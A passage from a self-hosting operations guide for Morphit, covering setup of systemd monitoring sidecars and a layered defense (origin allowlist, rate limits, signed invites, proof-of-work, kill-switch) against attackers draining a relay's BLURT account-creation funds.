instantaneous temperature check can't see: a drive that briefly
spiked above threshold between samples, and a drive whose own
firmware has flagged sustained thermal stress.  Drives that
don't support SCT thermal logging are silently skipped (no
event emitted).

Setup:

```sh
# 1. Install smartmontools.
sudo apt install -y smartmontools

# 2. (Optional) Operator-tuned thresholds.
sudo install -m 0644 -o root -g root /dev/stdin \
     /etc/morphit/smartctl-monitor.env <<'ENV'
MORPHIT_SMART_TEMP_CRITICAL=55   # tighter for hot data centres
MORPHIT_SMART_TEMP_WARN=45
ENV

# 3. Install + enable.
sudo cp /opt/morphit/ops/systemd/morphit-smartctl-monitor.service \
        /opt/morphit/ops/systemd/morphit-smartctl-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-smartctl-monitor.timer
```

Caveats: SMART monitoring is most useful on bare-metal hosts.
On most VPS providers the disks are virtualized and smartctl
reports either nothing or the host's own disks, so the alerts
may be uninformative.  Useful for self-hosted dedicated
hardware.

#### fail2ban observability — `morphit-fail2ban-monitor`

Polls `fail2ban-client status` every 5 minutes.  Alerts on
daemon-down (meaning brute-force is NOT being blocked) and
ban-count spikes (meaning attack in progress).  Delta-tracks
total bans across runs for ban-rate detection.

Events emitted:

| Event | Tier | Trigger |
|---|---|---|
| `daemon_unreachable` | CRITICAL | fail2ban-client cannot reach the daemon |
| `jail_critical_ban_count` | CRITICAL | currently-banned ≥ `MORPHIT_FAIL2BAN_BAN_CRITICAL` (50) |
| `jail_high_ban_count` | WARN | currently-banned ≥ `MORPHIT_FAIL2BAN_BAN_WARN` (15) |
| `jail_ban_rate_warn` | WARN | bans/hour rate ≥ 100 (delta-tracked) |
| `fail2ban_unavailable` | INFO | fail2ban-client not in PATH |

Per-jail overrides via env vars
`MORPHIT_FAIL2BAN_<UPPERCASE-JAIL>_CRITICAL` and `_WARN` — e.g.
a busy SSH jail might want `MORPHIT_FAIL2BAN_SSHD_CRITICAL=100`
while a quiet postfix jail uses the default 50.

Setup:

```sh
# 1. fail2ban itself must already be running (§34 covers install).

# 2. (Optional) operator-tuned thresholds.
sudo install -m 0644 -o root -g root /dev/stdin \
     /etc/morphit/fail2ban-monitor.env <<'ENV'
MORPHIT_FAIL2BAN_BAN_CRITICAL=50
MORPHIT_FAIL2BAN_BAN_WARN=15
MORPHIT_FAIL2BAN_SSHD_CRITICAL=100   # SSH jail is allowed to be loud
ENV

# 3. State dir for ban-rate delta tracking.
sudo mkdir -p /var/lib/morphit-fail2ban-monitor
sudo chmod 0750 /var/lib/morphit-fail2ban-monitor

# 4. Install + enable.
sudo cp /opt/morphit/ops/systemd/morphit-fail2ban-monitor.service \
        /opt/morphit/ops/systemd/morphit-fail2ban-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-fail2ban-monitor.timer
```

#### Linux software RAID — `morphit-mdadm-monitor`

Reads `/proc/mdstat` every 15 minutes.  No package install
needed — `/proc/mdstat` is in the kernel.  Safe to enable
defensively on any host: exits silently if no md arrays exist.

Events emitted:

| Event | Tier | Trigger |
|---|---|---|
| `array_failed` | CRITICAL | Array no longer functional (all devices gone) |
| `array_degraded` | CRITICAL | One or more devices failed/missing |
| `array_resyncing` | INFO | Array rebuilding (normal after disk replacement) |

Setup:

```sh
sudo cp /opt/morphit/ops/systemd/morphit-mdadm-monitor.service \
        /opt/morphit/ops/systemd/morphit-mdadm-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-mdadm-monitor.timer
```

No service user setup needed — the unit uses `DynamicUser=true`
since `/proc/mdstat` is world-readable.

#### Kernel-log monitor — `morphit-dmesg-monitor`

Scans the kernel ring buffer (`dmesg`) every 5 minutes for
events the host-resource sidecar can't see: the host-monitor
sees memory pressure *building*; the dmesg-monitor sees the
consequences when it broke.

State is cursor-based at `/var/lib/morphit-dmesg-monitor/last-cursor`
so successive runs don't re-alert on old events.

Events emitted:

| Event | Tier | Trigger |
|---|---|---|
| `oom_kill` | CRITICAL | Kernel killed a process to free memory |
| `kernel_oops` | CRITICAL | Kernel detected an internal error |
| `kernel_panic` | CRITICAL | Kernel panicked (host may be unstable) |
| `hardware_error` | CRITICAL | MCE / EDAC / ATA / I/O error |
| `segfault_in_morphit` | CRITICAL | A morphit-related process segfaulted |
| `segfault_other` | WARN | Some other process segfaulted |
| `fd_exhausted` | WARN | Fork failed (out of FDs/PIDs) |
| `dmesg_unreadable` | INFO | dmesg not readable (service must run as root) |

Each alert includes the raw kernel-log line (first 200 chars)
so you can pattern-match in `journalctl` for context.

Setup:

```sh
# 1. State dir.
sudo mkdir -p /var/lib/morphit-dmesg-monitor
sudo chmod 0750 /var/lib/morphit-dmesg-monitor

# 2. Install + enable.  (Service runs as root because
# kernel.dmesg_restrict=1 is the default since Debian 12.
# Hardening uses CapabilityBoundingSet=CAP_SYSLOG to confine it.)
sudo cp /opt/morphit/ops/systemd/morphit-dmesg-monitor.service \
        /opt/morphit/ops/systemd/morphit-dmesg-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-dmesg-monitor.timer
```

#### Docker image CVE rescan — `morphit-trivy-monitor`

Daily scan of running Docker images (typically just BunkerWeb,
when deployed) for CRITICAL + HIGH severity CVEs disclosed since
deploy.  Without this monitor, an operator wouldn't know they
were running a vulnerable BunkerWeb until they happened to read
a CVE advisory and remembered they had it deployed.

Events emitted:

| Event | Tier | Trigger |
|---|---|---|
| `image_critical_vulns` | CRITICAL | Image has ≥ `MORPHIT_TRIVY_CRITICAL_THRESHOLD` (default 1) CRITICAL CVEs |
| `image_high_vulns` | WARN | Image has ≥ `MORPHIT_TRIVY_HIGH_THRESHOLD` (default 5) HIGH CVEs |
| `image_scan_failed` | WARN | trivy returned no output for an image |
| `image_scan_clean` | INFO | No actionable findings (daily digest) |
| `trivy_unavailable` | INFO | trivy not installed |

Setup:

```sh
# 1. Install trivy from the Aqua Security apt repo.
sudo install -d -m 0755 /etc/apt/keyrings
wget -qO - https://aquasecurity.github.io/trivy-repo/deb/public.key \
   | sudo tee /etc/apt/keyrings/trivy.asc > /dev/null
echo "deb [signed-by=/etc/apt/keyrings/trivy.asc] \
https://aquasecurity.github.io/trivy-repo/deb $(lsb_release -cs) main" \
  | sudo tee /etc/apt/sources.list.d/trivy.list > /dev/null
sudo apt update && sudo apt install -y trivy jq

# 2. (Optional) operator-tuned thresholds.
sudo install -m 0644 -o root -g root /dev/stdin \
     /etc/morphit/trivy-monitor.env <<'ENV'
MORPHIT_TRIVY_CRITICAL_THRESHOLD=1
MORPHIT_TRIVY_HIGH_THRESHOLD=5
ENV

# 3. Install + enable.
sudo cp /opt/morphit/ops/systemd/morphit-trivy-monitor.service \
        /opt/morphit/ops/systemd/morphit-trivy-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-trivy-monitor.timer
```

Outbound network requirements: trivy needs to pull its CVE DB
from `ghcr.io` (with `mirror.gcr.io` as fallback).  Add both to
your outbound firewall allowlist if you have one.

Note: most CVEs in base images are not exploitable in the way
you're using the container.  When trivy alerts on a CVE that
doesn't apply to your setup, add it to `/etc/morphit/.trivyignore`
to silence future alerts for that CVE ID specifically.

#### Postfix queue monitor — `morphit-postfix-monitor`

Watches the postfix mail queue depth + oldest-message age every
15 minutes.  Solves a critical observability gap: if email
alerting silently fails (smarthost credentials rotated, TLS
bumped, network down), emails pile up in the postfix queue and
the operator hears nothing.  This sidecar makes "alerts aren't
arriving" itself become an alert.

Useful only if you use postfix as your alerting smarthost (per
the §37.14 alerting role).  Skip if you use a different alerting
mechanism.

Events emitted:

| Event | Tier | Trigger |
|---|---|---|
| `queue_critical` | CRITICAL | Queue depth ≥ 100 OR oldest message > 120 min |
| `queue_warn` | WARN | Queue depth ≥ 25 OR oldest message > 30 min |
| `queue_clean` | INFO | Queue empty or below thresholds |
| `postfix_unavailable` | INFO | postqueue not in PATH |

All thresholds env-tunable in `/etc/morphit/postfix-monitor.env`.

Setup:

```sh
# Postfix itself must be installed already (per §37.14).
# Verify with:
which postqueue || sudo apt install -y postfix

# Install + enable the monitor.
sudo cp /opt/morphit/ops/systemd/morphit-postfix-monitor.service \
        /opt/morphit/ops/systemd/morphit-postfix-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-postfix-monitor.timer
```

#### TLS cert expiry + renewal-stall detector — `morphit-certbot-monitor`

Daily check that certbot is keeping each TLS certificate renewed.
certbot renews by itself: its timer runs twice a day and renews a
certificate once it is due (for Let's Encrypt's 90-day certificates,
when fewer than 30 days are left). So 30 days left is normal and
says nothing. This sidecar warns when a renewal is **overdue** — due
for a week and still not done — which means renewal broke (DNS
change, port 80 firewall, rate limit, a stopped timer), with more
than three weeks left to fix it. Whatever the settings, it is
CRITICAL with a day left and once the certificate has expired.

When certbot is due comes from the certificate's renewal file
(`renew_before_expiry`: a number of days, weeks or months), else the
earlier of certbot 2.x's 30 days (Ubuntu 24.04 ships 2.9) and certbot
4 and later's third of the lifetime (half, for a certificate shorter
than 10 days); for Let's Encrypt's 90-day certificates both are 30
days. The grace is at most half of that window. The certificate's age
comes from the certificate itself (its issue date), not from
certbot's log, which certbot starts afresh on every run.

Events emitted (90-day certificate):

| Event | Tier | Trigger |
|---|---|---|
| `cert_expiry_warn` | WARN | Renewal overdue by the grace days (7): 23 days left |
| `renewal_stalled` | CRITICAL | 7 days left (or 1, or expired), not renewed in 14+ days |
| `cert_expiry_critical` | CRITICAL | The same, issued under 14 days ago (a short-lived certificate) |
| `certbot_unavailable` | INFO | openssl or `/etc/letsencrypt/live/` missing |

All thresholds env-tunable (whole numbers; anything else falls back
to the default). `MORPHIT_CERTBOT_EXPIRY_WARN_DAYS`
(optional) warns at that many days left instead, but only when it is
lower than the renewal point minus the grace: a warning before
certbot is due can only be a false alarm.

To see for yourself that renewal works (a test renewal against Let's
Encrypt's test server; it changes nothing):

```sh
sudo certbot renew --dry-run
systemctl list-timers certbot.timer
```

Setup:

```sh
# certbot itself must be installed (per §35 TLS role).
# Verify with:
test -d /etc/letsencrypt/live || echo "certbot not configured yet"

# (Optional) operator-tuned thresholds.
sudo install -m 0644 -o root -g root /dev/stdin \
     /etc/morphit/certbot-monitor.env <<'ENV'
MORPHIT_CERTBOT_EXPIRY_CRITICAL_DAYS=7
MORPHIT_CERTBOT_RENEWAL_GRACE_DAYS=7
MORPHIT_CERTBOT_RENEWAL_STALL_DAYS=14
ENV

# Install + enable.
sudo cp /opt/morphit/ops/systemd/morphit-certbot-monitor.service \
        /opt/morphit/ops/systemd/morphit-certbot-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-certbot-monitor.timer
```

#### Pending security updates monitor — `morphit-apt-monitor`

Daily count of pending security updates.  Surfaces the same
information the motd shows but operators stop reading after the
first month — this routes them through the same alert channel
as everything else.  Debian/Ubuntu only.

Events emitted:

| Event | Tier | Trigger |
|---|---|---|
| `security_updates_critical` | CRITICAL | Security updates pending ≥ 10 |
| `security_updates_warn` | WARN | Security updates pending ≥ 1 |
| `updates_pending_info` | INFO | Non-security updates only (daily digest) |
| `apt_unavailable` | INFO | apt not in PATH |

Setup:

```sh
# (Optional) operator-tuned thresholds.
sudo install -m 0644 -o root -g root /dev/stdin \
     /etc/morphit/apt-monitor.env <<'ENV'
MORPHIT_APT_SECURITY_CRITICAL=10
MORPHIT_APT_SECURITY_WARN=1
ENV

# Install + enable.
sudo cp /opt/morphit/ops/systemd/morphit-apt-monitor.service \
        /opt/morphit/ops/systemd/morphit-apt-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-apt-monitor.timer
```

Note: the sidecar runs `apt-get update` itself before counting,
so it always reports against fresh package lists.  Outbound
network requirements: same as your apt install (e.g.
archive.ubuntu.com).

#### Docker Compose service health monitor — `morphit-compose-monitor`

Watches Docker Compose service health-check status + restart
counts every 5 minutes.  Catches three patterns: services
reporting `health: unhealthy` (canonical compose signal),
services in state `exited` when they should be running, and
services in restart loops (high `RestartCount` over short time).

Most useful with the BunkerWeb deploy path (§32).  Useless on
bare-metal-only — the sidecar exits cleanly with an INFO event
in that case.

Events emitted:

| Event | Tier | Trigger |
|---|---|---|
| `service_unhealthy` | CRITICAL | docker compose ps reports `Health: unhealthy` |
| `service_exited` | CRITICAL | Service stopped unexpectedly |
| `service_restart_loop` | WARN | RestartCount ≥ 5 (env-tunable) |
| `docker_unavailable` | INFO | Docker / Compose v2 plugin missing |

Setup:

```sh
# (Optional) operator-tuned threshold + project list.
sudo install -m 0644 -o root -g root /dev/stdin \
     /etc/morphit/compose-monitor.env <<'ENV'
MORPHIT_COMPOSE_RESTART_THRESHOLD=5
MORPHIT_COMPOSE_PROJECTS=/opt/morphit/ops/bunkerweb
ENV

# Install + enable.
sudo cp /opt/morphit/ops/systemd/morphit-compose-monitor.service \
        /opt/morphit/ops/systemd/morphit-compose-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-compose-monitor.timer
```

For multiple compose stacks: `MORPHIT_COMPOSE_PROJECTS=` accepts
a space-separated list of project directories.

#### systemd unit-health monitor — `morphit-systemd-monitor`

Watches `morphit-*` units (plus any in `MORPHIT_SYSTEMD_WATCH`)
for **failed state** and **high restart counts**.  This closes
a gap journalctl-based alerting can't cover: a unit that fails
to even start emits no journal output for the bot to route, so
a failed-start would be silently invisible without this sidecar.

Events emitted:

| Event | Tier | Trigger |
|---|---|---|
| `unit_failed` | CRITICAL | `systemctl is-failed` returns true for a watched unit |
| `unit_restart_loop` | WARN | `NRestarts ≥ 10` (env-tunable) on a still-running unit |
| `unit_missing` | WARN | A unit named in `MORPHIT_SYSTEMD_WATCH` does not exist (config drift) |
| `systemctl_unavailable` | INFO | systemctl not in PATH |

Setup:

```sh
# (Optional) tuning + extra units to watch.
sudo install -m 0644 -o root -g root /dev/stdin \
     /etc/morphit/systemd-monitor.env <<'ENV'
MORPHIT_SYSTEMD_RESTART_THRESHOLD=10
MORPHIT_SYSTEMD_WATCH="postgres@16-main.service docker.service"
ENV

sudo cp /opt/morphit/ops/systemd/morphit-systemd-monitor.service \
        /opt/morphit/ops/systemd/morphit-systemd-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-systemd-monitor.timer
```

#### Journal disk-usage monitor — `morphit-journald-monitor`

Daily check of journald's own disk usage + time span covered.
Catches the "journal silently grew to 8 GB over six months"
pattern: without `SystemMaxUse=` in `/etc/systemd/journald.conf`,
the journal can fill the disk; operators usually find out only
when the disk is full.

Events emitted:

| Event | Tier | Trigger |
|---|---|---|
| `journal_size_critical` | CRITICAL | Journal disk usage > 4 GB |
| `journal_size_warn` | WARN | > 1 GB |
| `journal_rotation_stale` | WARN | Span > 90 days AND > 500 MB (config-drift indicator) |
| `journalctl_unavailable` | INFO | journalctl not in PATH |

Setup:

```sh
sudo cp /opt/morphit/ops/systemd/morphit-journald-monitor.service \
        /opt/morphit/ops/systemd/morphit-journald-monitor.timer \
        /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now morphit-journald-monitor.timer
```

Recommended companion: set `SystemMaxUse=1G` (or your preferred
cap) in `/etc/systemd/journald.conf` and
`sudo systemctl restart systemd-journald` so the disk-usage
ceiling is enforced.

### Deploying all sidecars at once via Ansible

The repository ships an Ansible playbook at `ops/ansible/` that
wraps all the above into opt-in roles.  Set `enable_*: true` for
the sidecars you want in `group_vars/all.yml`, populate the
`vault_matrix_bot_access_token` in `group_vars/vault.yml` if
using Matrix, and:

```sh
cd /opt/morphit/ops/ansible
ansible-playbook -i inventory/hosts.yml playbook.yml --tags monitors
```

The `monitors` tag runs only the sidecar roles, leaving the rest
of the deploy untouched — convenient for adding monitoring to an
already-deployed instance.

## 17. Relay origin allowlist — protecting your instance from billing drift

The relay pays the ~100 BLURT account-creation fee on every
`account_create` op it broadcasts. Without origin
enforcement, **any web page, `curl` invocation, or script
anywhere on the internet can POST to your relay's
`/v1/account/create` and you'll spend ~100 BLURT for it.** Three
concrete scenarios:

1. **Community mirror misconfiguration.** Another operator
   forks Morphit, forgets to update `MORPHIT_RELAY_ORIGIN` in
   their frontend build, and their users' signups hit your
   relay. You silently fund their community.
2. **Hostile frontend.** Someone deliberately runs a frontend
   that points at your relay to drain your funds.
3. **`curl` spam.** A signup-bot that doesn't care about
   browser CORS can POST directly.

The relay defends against all three with an **origin
allowlist** — a server-side check on `/v1/account/create` that
rejects any request whose `Origin` header isn't on your
allowlist.

### What goes in the allowlist?

The `Origin` header reflects **where the browser loaded the page
from** — not where your backend services live. Your frontend's
public URL is what the browser sends, regardless of whether the
backend is on the same server, a different VPS, a CDN, or
localhost. Two common topologies:

**Colocated (one host, one public hostname — the recommended
default).** Your frontend, relay, and indexer all run on
`vps.example.com`, fronted by nginx. Users browse to
`https://morphit.example.com/` and the browser sends `Origin:
https://morphit.example.com` on POSTs to the relay at
`https://morphit.example.com/relay/v1/account/create`. This is
still a "same-origin POST" and browsers include the Origin
header for POSTs even when same-origin.

In this topology — which is what the frontend defaults to (see
§14 "Recommended single-hostname layout") — the relay and
indexer do **not** need their own DNS entries. The frontend
hits `/relay/*`, `/v1/*`, and `/rss/*` as relative paths on the
same origin, and nginx reverse-proxies them to loopback. Your
allowlist needs only the one public hostname:

```
MORPHIT_RELAY_ALLOWED_ORIGINS=https://morphit.example.com
```

Note: "localhost" does NOT appear as the Origin even though the
nginx proxy internally forwards to `127.0.0.1:8080`. The browser
only sees the public URL. Use `http://localhost:5173` only for
local dev where you literally load the page from localhost.

**Split (relay on separate subdomain).** Your relay is on
`relay.morphit.example.com` while the frontend is on
`morphit.example.com`. This requires the frontend to be built
with `MORPHIT_RELAY_ORIGIN=https://relay.morphit.example.com`
overriding the default (see §14 "Split topology"). Users browse
the frontend; browser sends `Origin: https://morphit.example.com`
when POSTing to the relay on `relay.morphit.example.com`. This is
a cross-origin POST. The allowlist entry is still the FRONTEND's
origin, not the relay's:

```
MORPHIT_RELAY_ALLOWED_ORIGINS=https://morphit.example.com
```

**Multiple frontends against one relay.** If you run several
mirrors (.onion, i2p, a .com) all pointing at the same relay,
list them all:

```
MORPHIT_RELAY_ALLOWED_ORIGINS=https://morphit.example.com,http://abc123xyz.onion,http://b32addr.i2p
```

### Configuration

Set the allowed origins in your relay systemd unit:

```ini
# Comma-separated list of exact-match origins (scheme + host +
# optional port, no path, no wildcards). Every frontend that
# should be allowed to create accounts via this relay goes here.
Environment="MORPHIT_RELAY_ALLOWED_ORIGINS=https://morphit.example.com,https://mirror.example.com"
```

The relay validates this at startup: an empty allowlist makes it
**refuse to start** (it throws `MORPHIT_RELAY_ALLOWED_ORIGINS must
list at least one origin`) rather than run wide open — a fail-closed
default.

Reload + restart:

```sh
sudo systemctl daemon-reload
sudo systemctl restart morphit-relay.service
```

### Matching rules (read carefully)

- **Exact match.** `https://morphit.example.com` does NOT match
  `https://www.morphit.example.com` or
  `https://morphit.example.com:8443`. Add each variant
  explicitly if you serve the same frontend under multiple
  hostnames.
- **Scheme matters.** `http://` and `https://` are distinct
  origins. Production instances should only list `https://`.
- **Port matters.** If you serve on a non-default port, include
  it. For testing, `http://localhost:5173` is the usual Vite
  dev-server origin.
- **No wildcards.** The allowlist is a plain `Set<string>` and
  `includes` is exact.

### Behavior

- Request with `Origin` in the allowlist → proceeds normally.
- Request with `Origin` present but not in the allowlist → 403
  with `{ code: "origin_not_allowed" }`.
- Request with no `Origin` header at all → 403 with
  `{ code: "origin_required" }`. Modern browsers always send
  `Origin` on cross-origin POSTs, so a missing header almost
  always means a non-browser client.

Read-only endpoints (`/v1/account/availability`, `/v1/health`)
are NOT gated by the allowlist. Availability is expected to be
called from curl by operators debugging; health is a liveness
probe.

### Reading the logs

Rejections are logged under module `relay-origin`, deduplicated
per (code, origin) pair within a 5-minute window so a sustained
curl-storm doesn't flood the journal. Grep for the module name
when debugging:

```sh
sudo journalctl -u morphit-relay.service | grep '\[relay-origin\]'
```

Two log lines to expect:

- **`rejected_disallowed_origin`** (WARN) — someone's browser
  sent an Origin you haven't listed. The log payload includes
  the rejected origin AND your configured allowlist so you can
  see the fix in one line. This is the signal that matters
  during setup or when moving to a new hostname.
- **`rejected_missing_origin`** (INFO) — a request arrived with
  no Origin header. Almost always a non-browser client (curl,
  bot, or a custom script). Usually ignorable; frequent hits
  suggest someone is probing your endpoint.

### What if legitimate users see origin_required?

First, check `Origin` is actually being sent by their browser.
Ad-blockers and privacy extensions occasionally strip it, but
that's rare on POST. If a user consistently can't sign up and
reports that error, they're probably using an ancient browser
or an aggressive privacy tool — the relay is correctly
refusing to spend funds on an unverifiable request. Point them
at a standard browser.

If your OWN users are getting origin_not_allowed, it means your
frontend is serving from an origin you didn't list. Common
causes:

- You added a new hostname or moved to a CDN and forgot to add
  the new origin.
- You're testing from `http://localhost:5173` without adding
  it. Add it to `MORPHIT_RELAY_ALLOWED_ORIGINS` for the
  duration of testing; remove for production if localhost
  doesn't belong there.
- Your production frontend is on `https://example.com` but
  the allowlist says `https://www.example.com`. Add both or
  redirect one canonically.

### Limits of this defense

An attacker can still forge the `Origin` header with `curl` or
a custom HTTP client. The allowlist raises the friction from
"paste a URL into the browser" to "write a script that spoofs
Origin," which is material for most classes of casual abuse —
but it is NOT a rate-limit or a bot-defense. Your existing
per-IP rate limiters (hourly + daily) do that job. The origin
allowlist specifically closes the "other frontends billing my
relay" gap, nothing more.

If you need cryptographic assurance that a request came from
your own frontend, that requires a shared-secret scheme
(frontend embeds a token at build time, relay validates the
token). That's a larger design change not yet built.

## 18. Signup-drain prevention — the full defense stack

The relay's `/v1/account/create` endpoint pays the ~100 BLURT
account-creation fee inline (from `@morphit-relay`'s liquid BLURT)
to create each new Blurt account (see ADR-0010 §4, as amended), then
sends the new account 4 BLURT, so each successful signup spends
~104 BLURT of your relay's balance.
Without defenses, a third-party operator who forges the
`Origin` header (server-side scripts can) could attribute THEIR
users' registrations to YOUR relay, draining your relay's BLURT and
forcing you to pause signups or keep topping up out-of-cycle
(BLURT-expensive).  The signup-drain defense is a layer cake;
each layer is cheap, additive, and tunable.  None alone is
sufficient; together they make drains **bounded, detectable fast,
and reversible**.

**Where these settings go.** Every `MORPHIT_RELAY_*` value below
belongs in **`/etc/morphit/relay.env`** on the relay's server, as a
plain `KEY=value` line, followed by `sudo systemctl restart
morphit-relay`. The snippets below are written as systemd
`Environment=` lines for readability only: the relay's unit reads
`/etc/morphit/relay.env` itself *after* systemd sets the
environment, so a value that file sets (the installer writes
`MORPHIT_RELAY_SIGNUP_ENABLED` and `MORPHIT_RELAY_SIGNUP_DAILY_CEILING`
there) **always wins over** an `Environment=` line in a drop-in.
Edit the file.

### Layer 1: Kill-switch

Instant halt. When something goes wrong, flip this first — on the
relay's server, no restart:

```sh
sudo touch /var/lib/morphit-relay/SIGNUPS_DISABLED    # pause (within 1 s)
sudo rm /var/lib/morphit-relay/SIGNUPS_DISABLED       # resume
```

The relay keeps its state in `MORPHIT_RELAY_DATA_DIR`, by default
`/var/lib/morphit-relay` (created by the relay at boot, mode 0700,
and by the unit's `StateDirectory=morphit-relay`), and polls for
the `SIGNUPS_DISABLED` file there every second. At boot it logs
`signup_state_dir_ready` and `kill_switch_armed` (with the watched
path), or `signup_state_dir_not_writable` with the exact fix
command. Before v1.20.0 no installer set this directory, so the
file did nothing and the daily ceiling reset on every restart.
v1.20.0 used `/var/lib/morphit/relay`, which the relay could not
enter (`/var/lib/morphit` is `morphit:morphit` 0750 and the relay
runs as root with no capabilities), so on v1.20.0 the same was
true. v1.20.1 moves it: the upgrade carries over anything in the
old directory (a `SIGNUPS_DISABLED` file stays in effect) and
leaves `/var/lib/morphit/relay` as a link to the new one.

The slower alternative (needs a restart) is
`MORPHIT_RELAY_SIGNUP_ENABLED=false` in `/etc/morphit/relay.env`,
then `sudo systemctl restart morphit-relay`.

Either way, both `/v1/account/invite` and `/v1/account/create`
return `503` with `code: "signups_disabled"`. The frontend shows a
"signups temporarily unavailable, please try another Morphit
mirror" message.

### Layer 2: Global daily ceiling

Hard cap on successful signups per UTC day.  Bounds worst-case
spend to `ceiling` signups per day; in BLURT terms that's
`ceiling × (account_creation_fee + 4)` BLURT at risk (where the fee
is whatever the chain's `account_creation_fee`
witness-parameter is at claim time, typically ~100 BLURT, and the
4 BLURT is the transfer to each new account).  Reset
at UTC midnight. The count is persisted in
`/var/lib/morphit-relay/signup-ceiling.json`
(`MORPHIT_RELAY_SIGNUP_CEILING_PERSIST_PATH` overrides it), so a
relay restart does not reset it.

**Fee-spike refusal (v1.20.0).** The relay pays the chain's *live*
`account_creation_fee`. If that fee is more than **1.5×** your
configured `MORPHIT_INDEXER_ACCOUNT_CREATION_FEE_BLURT`, it refuses
to broadcast any `account_create` (`503`, code `relay_fee_spike`;
journal event `relay_fee_spike_refused` with `observed_blurt` and
`configured_blurt`) and spends nothing (`FEE_REFUSE_MULTIPLIER` in
`apps/relay/src/blurt/client.ts`). Above a 10% difference it also
logs a warning once per boot. When the witnesses really changed
the fee (check `condenser_api.get_chain_properties` or any Blurt
block explorer), set the new value in `/etc/morphit/relay.env` and
`sudo systemctl restart morphit-relay`; signups resume once the
live fee is within 1.5× of it. The relay's verbose `/v1/health`
reports the live fee as `account_creation_fee_blurt`.

```ini
# Default 50/day. Start conservative at launch — raise as you
# observe real traffic.
Environment="MORPHIT_RELAY_SIGNUP_DAILY_CEILING=50"
```

When the ceiling is hit, one structured log line fires (module
`signup-ceiling`):

```sh
sudo journalctl -u morphit-relay.service | grep '\[signup-ceiling\]'
```

Expect `ceiling_reached` at level `error`. Further signups that
day return `code: "daily_ceiling_reached"` with a `resets_at`
timestamp so the frontend can tell the user when to try again.

**When to raise:** you're regularly hitting the ceiling during
normal operation (not during attacks). Start at 50/day; at
steady state, you want the ceiling to be `2×` your observed
peak legitimate day. Raising mid-attack is exactly wrong — the
ceiling is your budget-backstop.

### Layer 3: Per-IP spacing

Two mechanisms stack per IP address:

1. A hard daily cap (`MORPHIT_RELAY_CREATE_RATE_PER_DAY`,
   default 2).
2. A minimum gap between this IP's signups
   (`MORPHIT_RELAY_CREATE_SPACING_MINUTES`, default 60). Even
   if the IP has daily capacity left, a second signup within
   the gap is rejected.

```ini
Environment="MORPHIT_RELAY_CREATE_RATE_PER_DAY=2"
Environment="MORPHIT_RELAY_CREATE_SPACING_MINUTES=60"
```

Rejected with `code: "spacing_cooldown"` and a
`retry_after_minutes` field. The frontend shows:

> You recently created an account. Please wait N more minute(s)
> before creating another.

This layer targets the "family of four on one Wi-Fi" UX case:
legitimate, allowed, but spaced out. It also defeats the
"cheap VPS, one IP, 50 signups/day" variety of attacker.

### Layer 4: Signed invite tokens (two-step signup)

Account creation is not a single request — it's two. First the
client POSTs to `/v1/account/invite`. If the relay approves,
it returns a short-lived HMAC-signed invite bound to the
client's IP hash. The client then POSTs to
`/v1/account/create` with the invite as part of the body. The
relay verifies the signature, expiry, IP binding, and marks
the invite used before broadcasting to the chain.

Why two steps:

- The signing secret is server-only. An attacker who downloads
  the frontend bundle gets nothing.
- The invite endpoint is where expensive checks live (rate
  limit + PoW). The create endpoint stays focused on
  signature verification + chain op.
- Short TTL (10 min default) makes stockpiling impractical.
- Single-use via in-memory nonce map prevents replay.

```ini
# Optional: persistent HMAC secret. If unset, the relay
# generates a random 32-byte secret at boot (ephemeral — invites
# in flight don't survive a restart, which is acceptable since
# TTL is only 10 min).
Environment="MORPHIT_RELAY_INVITE_HMAC_SECRET=your-32-byte-random-secret"
```

Most operators should leave the secret unset. The ephemeral
default is safe and avoids the "secret file on disk" problem.

### Layer 5: Altcha proof-of-work (3rd attempt per IP per day)

Altcha is self-hosted client-side PoW. The browser runs ~1-2
seconds of SHA-256 work in a Web Worker before the invite is
granted. **No Cloudflare, no third-party calls, no tracking.**

Triggered on the 3rd+ invite request per IP per UTC day. The
first two attempts are frictionless. Normal users never see
Altcha unless they're retrying a lot after failures.

```ini
# 3 = altcha fires on the 3rd attempt. Lower = more friction
# for legit retry-after-failure users; higher = less defense
# against attackers who bypass per-IP limits.
Environment="MORPHIT_RELAY_ALTCHA_TRIGGER_COUNT=3"

# PoW difficulty. Default 2_000_000 → ~1s on a modern phone.
# Old Android on slow CPUs: ~2-3s.
Environment="MORPHIT_RELAY_ALTCHA_MAXNUMBER=2000000"

# Optional persistent HMAC secret, same semantics as invite.
Environment="MORPHIT_RELAY_ALTCHA_HMAC_SECRET=your-32-byte-random-secret"
```

The Altcha solver is **lazy-loaded** on the frontend: only
users who hit the 3rd attempt download the PoW code. All other
users pay zero bandwidth for this layer.

Frontend UX during solving:

> Verifying you're human… → Verified ✓ → Claiming…

### Layer 6: Anomaly-aware LOW_BALANCE alerts

Ties it all together. When the indexer's operator-balance
scanner fires a `LOW_BALANCE` alert on the relay account, it
probes the relay's `/v1/health?verbose=1` for current signup
stats and decides whether to append a kill-switch
recommendation.

Wire the probe in the indexer's env:

```ini
# Indexer systemd unit: URL to the relay's health endpoint.
# For colocated deployments (relay on same host as indexer),
# this hits loopback — no public exposure needed.
Environment="MORPHIT_INDEXER_RELAY_HEALTH_URL=http://127.0.0.1:8080/v1/health?verbose=1"
```

With the probe wired, a `LOW_BALANCE` alert payload gains a
`signup_anomaly` sub-object. Two anomaly conditions recommend
the kill-switch:

1. Current UTC hour's signup count ≥ 1/3 of the daily ceiling
   (rate would exhaust capacity in under 3 hours).
2. Current hour ≥ 2× today's peak hour AND ≥ 5 signups (spike
   relative to the day's normal).

When either triggers, the alert includes the recommendation
text:

